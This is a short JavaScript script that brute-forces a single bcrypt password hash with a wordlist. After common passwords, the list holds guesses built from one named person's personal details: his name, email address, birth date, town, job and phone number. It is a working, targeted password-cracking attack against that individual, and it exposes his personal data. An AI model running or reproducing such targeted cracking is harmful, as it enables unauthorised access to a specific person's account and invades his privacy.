const bcrypt = require('bcryptjs');

const hash = '$2a$10$G/R9OTj3Dz3cuukGRORn.erUNSw80iPKf7Qg.HV/PhyqF/rqKVBIe';

// Function to check if a guessed password matches the hash
async function checkPassword(guess) {
  const isMatch = await bcrypt.compare(guess, hash);
  return isMatch;
}

// Brute force common passwords
const commonPasswords = [
  'password',
  '123456',
  '123456789',
  'qwerty',
  'abc123',
  'password123',
  'mypassword123',
  'admin',
  'letmein',
  'welcome',
  'monkey',
  '1234567890',
  'password1',
  'qwerty123',
  'iloveyou',
  'princess',
  'rockyou',
  '1234567',
  '12345678',
  'password12',
  'mypassword',
  'password1234',
  'password12345',
  'password123456',
  'password1234567',
  'password12345678',
  'password123456789',
  'password1234567890',
  'mypassword1234',
  'mypassword12345',
  'mypassword123456',
  'mypassword1234567',
  'mypassword12345678',
  'mypassword123456789',
  'mypassword1234567890',
  'wael',
  'leb',
  'live',
  'com',
  'wael123',
  'leb123',
  'live123',
  'com123',
  'wael.leb',
  'wael.leb@live.com',
  'Wael',
  'Haydar',
  '1988',
  '0325',
  '19880325',
  'Choueifat',
  'Lebanon',
  'purchasing',
  'manager',
  'Beirut',
  'Lebanon',
  '+9613875220',
  '3875220',
  '875220',
  '1769298407059'
];

async function bruteForce() {
  for (const guess of commonPasswords) {
    const isMatch = await checkPassword(guess);
    if (isMatch) {
      console.log('Password found:', guess);
      return;
    }
  }
  console.log('Password not found in common list.');
}

bruteForce().catch(console.error);
